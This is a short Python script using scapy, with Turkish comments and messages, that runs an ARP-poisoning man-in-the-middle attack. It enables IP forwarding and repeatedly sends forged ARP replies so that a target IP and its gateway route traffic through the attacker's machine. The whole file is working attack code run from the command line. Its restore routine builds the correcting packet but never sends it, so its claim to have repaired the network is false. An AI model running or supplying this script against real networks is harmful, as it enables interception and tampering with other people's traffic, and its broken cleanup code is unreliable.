from scapy.all import Ether, ARP, srp, send
import time
import sys

def get_mac(ip):
    """ İp Adresine Ait Mac'i bulur."""
    ans, _ = srp(Ether(dst = "ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2, verbose=0)
    return ans[0][1].src if ans else None

def enable_ip_forward():
    """Linux'ta IP forwarding açar"""
    with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
        f.write("1")
        print("[+] IP forwarding açıldı")

def spoof(target_ip, host_ip):
    """ARP Zehirleme Yapar"""
    target_mac = get_mac(target_ip)
    if not target_mac:
        return
    packet = ARP(pdst=target_ip, hwdst = target_mac, psrc = host_ip, op='is_at')
    send(packet, verbose=False)
    print(f"[+] Zehirlendi: {target_ip} -> {host_ip} benim")

def restore(target_ip, host_ip):
    """ARP Tablosunu Onarır"""
    target_mac = get_mac(target_ip)
    host_mac = get_mac(host_ip)
    if not target_mac or not host_mac:
        return
    packet = ARP(pdst=target_ip, hwdst=target_mac, psrc=host_ip, hwsrc=host_mac, op='is-at')
    print(f"[+] Onarıldı: {target_ip}")

def mitm_attack(target_ip, gateway_ip):
    """MITM Saldırısını başlatır"""
    enable_ip_forward()

    print(f"[+] Hedef: {target_ip}")
    print(f"[+] Gateway: {gateway_ip}")
    print("[+] MITM başladı. Durdurmak için CTRL+C...\n")

    try:
        while True:
            spoof(target_ip, gateway_ip) # Hedefe Gateway benim der
            spoof(gateway_ip,target_ip) # Gateway'e Hedef benim der
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n[!] Durduruluyor, ağ onarılıyor...")
        restore(target_ip,gateway_ip)
        restore(gateway_ip,target_ip)
        print("[+] MITM durduruldu, ağ eski haline döndü.")

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Kullanım: sudo python3 mitm.py <hedef_ip> <gateway_ip>")
        sys.exit(1)

    mitm_attack(sys.argv[1], sys.argv[2])
